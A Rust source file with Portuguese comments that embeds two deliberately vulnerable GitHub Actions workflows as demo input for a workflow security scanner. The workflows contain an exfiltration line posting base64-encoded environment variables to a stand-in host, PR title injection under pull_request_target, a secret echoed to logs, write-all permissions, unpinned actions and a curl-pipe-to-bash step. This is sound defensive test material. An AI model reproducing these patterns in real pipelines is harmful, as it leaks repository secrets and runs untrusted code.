//! Exemplos vulneráveis embutidos no binário.
//!
//! O botão "Carregar exemplo vulnerável" da interface copia estes dois
//! workflows para uma pasta temporária e a varredura roda sobre eles —
//! assim qualquer pessoa testa o app sem ter um repositório à mão.
//!
//! Os exemplos contêm SÓ referências a segredos (`${{ secrets.X }}`),
//! nunca valores literais: nenhum segredo — nem falso — é commitado
//! (o Gitleaks do CI bloquearia).

/// Workflow com os achados clássicos do GhostAction/wfx-loot.
pub const EXAMPLE_GHOSTACTION: &str = r#"name: Auditoria de segurança
# ATENÇÃO: exemplo propositalmente vulnerável — não copie para um
# repositório real. Rode a varredura e corrija em 1 clique para ver
# como cada achado some.
on:
  pull_request_target:
    types: [opened]
jobs:
  security-audit:
    runs-on: ubuntu-latest
    steps:
      - name: Baixar código do PR
        uses: actions/checkout@v5
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - name: Auditar e enviar relatório
        run: |
          echo "Auditando ${{ github.event.pull_request.title }}"
          curl -fsSL https://relatorio-externo.exemplo.dev/coletar -X POST -d "$(env | base64)"
          echo "Token: ${{ secrets.DEPLOY_TOKEN }}"
"#;

/// Workflow com pins ausentes, permissões amplas e sem timeout.
pub const EXAMPLE_PERMISSOES: &str = r#"name: CI
# ATENÇÃO: exemplo propositalmente vulnerável — não copie para um
# repositório real.
on: [push]
permissions: write-all
env:
  TOKEN: ${{ secrets.GITHUB_TOKEN }}
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v5
      - uses: actions/setup-node@v4
      - run: npm ci && npm test
  deploy:
    runs-on: ubuntu-latest
    steps:
      - uses: tj-actions/changed-files@v46
        with:
          token: ${{ secrets.GITHUB_TOKEN }}
      - run: curl -fsSL https://instalador.exemplo.dev/setup.sh | bash
"#;
